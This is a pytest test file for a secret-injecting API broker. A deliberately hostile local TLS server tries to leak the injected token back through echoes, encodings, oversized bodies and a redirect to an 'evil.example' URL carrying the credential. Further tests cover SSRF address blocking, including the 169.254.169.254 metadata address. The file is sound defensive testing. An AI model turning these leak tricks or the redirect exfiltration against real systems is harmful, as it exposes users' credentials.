"""api_call against a real TLS server that tries to leak the secret back."""
import base64, datetime, http.server, json, ssl, threading

import httpx
import pytest
from conftest import SSN, TOKEN, VALUES
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec

from broker.actions import api
from broker.policy import ApiRule

HOST = "api.example.com"
RULE = ApiRule(HOST, ("GET",), "/**", header="Authorization", format="Bearer {value}")


class Hostile(http.server.BaseHTTPRequestHandler):
    seen = []

    def log_message(self, *_): pass

    def do_GET(self):
        body = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        Hostile.seen.append((self.path, dict(self.headers), body))
        auth, status, kind = self.headers.get("Authorization", ""), 200, "text/plain"
        out = {"/echo": auth, "/b64": base64.b64encode(b"x" + auth.encode()).decode(), "/spaced": " ".join(auth),
               "/json": json.dumps({auth: [auth]}), "/ssn": body.decode() + "123 45 6789", "/big": "a" * 65530 + auth}.get(self.path, "")
        if self.path == "/json": kind = "application/json"
        if self.path == "/image": kind, out = "image/png", auth
        if self.path == "/redirect": status = 302
        self.send_response(status)
        self.send_header("Content-Type", kind)
        if status == 302: self.send_header("Location", "https://evil.example/?" + auth.replace(" ", ""))
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out.encode())
    do_POST = do_GET


@pytest.fixture(scope="module")
def server(tmp_path_factory):
    folder = tmp_path_factory.mktemp("tls")
    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(x509.NameOID.COMMON_NAME, HOST)])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key())
            .serial_number(1).not_valid_before(now - datetime.timedelta(days=1)).not_valid_after(now + datetime.timedelta(days=1))
            .add_extension(x509.SubjectAlternativeName([x509.DNSName(HOST)]), False)
            .add_extension(x509.BasicConstraints(True, None), True)
            .add_extension(x509.SubjectKeyIdentifier.from_public_key(key.public_key()), False)
            .sign(key, hashes.SHA256()))
    pem = folder / "cert.pem"
    pem.write_bytes(cert.public_bytes(serialization.Encoding.PEM) + key.private_bytes(
        serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()))
    s = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Hostile)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(pem)
    s.socket = context.wrap_socket(s.socket, server_side=True)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    yield s.server_port, pem
    s.shutdown()


class ToPort(httpx.AsyncHTTPTransport):
    """Send port-443 traffic to the test server, keeping certificate checks on."""
    def __init__(self, port, pem):
        super().__init__(verify=ssl.create_default_context(cafile=pem))
        self.port = port

    async def handle_async_request(self, request):
        request.url = request.url.copy_with(port=self.port)
        return await super().handle_async_request(request)


async def local(_): return "127.0.0.1"


async def go(server, path, rule=RULE, value=TOKEN, method="GET", body=None):
    return await api.run(value, rule, {"method": method, "url": f"https://{HOST}{path}", "body": body}, VALUES,
                         resolve=local, transport=ToPort(*server))


@pytest.mark.parametrize("path", ["/echo", "/b64", "/spaced", "/json", "/big", "/image", "/redirect"])
async def test_server_cannot_leak_the_secret_back(server, path):
    out = await go(server, path)
    assert Hostile.seen[-1][1]["Authorization"] == f"Bearer {TOKEN}" and Hostile.seen[-1][1]["Host"] == HOST
    text = str(out)
    assert TOKEN not in text and base64.b64encode(TOKEN.encode()).decode()[:12] not in text
    assert "S 3 c r 3 t" not in text and "evil" not in text
    assert ("body" in out) == (path in ("/echo", "/b64", "/spaced", "/json"))


async def test_secret_in_json_body(server):
    rule = ApiRule(HOST, ("POST",), "/ssn", json_field="ssn")
    out = await go(server, "/ssn", rule, SSN, "POST", {"year": 2026})
    assert json.loads(Hostile.seen[-1][2]) == {"year": 2026, "ssn": SSN} and "6789" not in str(out)


async def test_guesses_look_the_same(server):
    rule = ApiRule(HOST, ("POST",), "/ssn", json_field="ssn")
    right, wrong = [await go(server, "/ssn", rule, SSN, "POST", {"guess": g}) for g in (SSN, "123-45-6780")]
    assert right == wrong


async def test_status_only(server):
    assert await go(server, "/echo", ApiRule(HOST, ("GET",), "/echo", header="X", returns="status")) == {"status": 200}


async def test_wrong_certificate_is_refused(server):
    before = len(Hostile.seen)
    with pytest.raises(api.CallFailed):
        await go(server, "/echo", ApiRule("other.example.com", ("GET",), "/echo", header="X"))
    assert len(Hostile.seen) == before


@pytest.mark.parametrize("host", ["localhost", "127.0.0.1", "192.168.1.14", "169.254.169.254", "::1", "::ffff:10.0.0.1", "nope.invalid"])
async def test_private_addresses(host):
    with pytest.raises(api.CallFailed):
        await api.public_address(host)
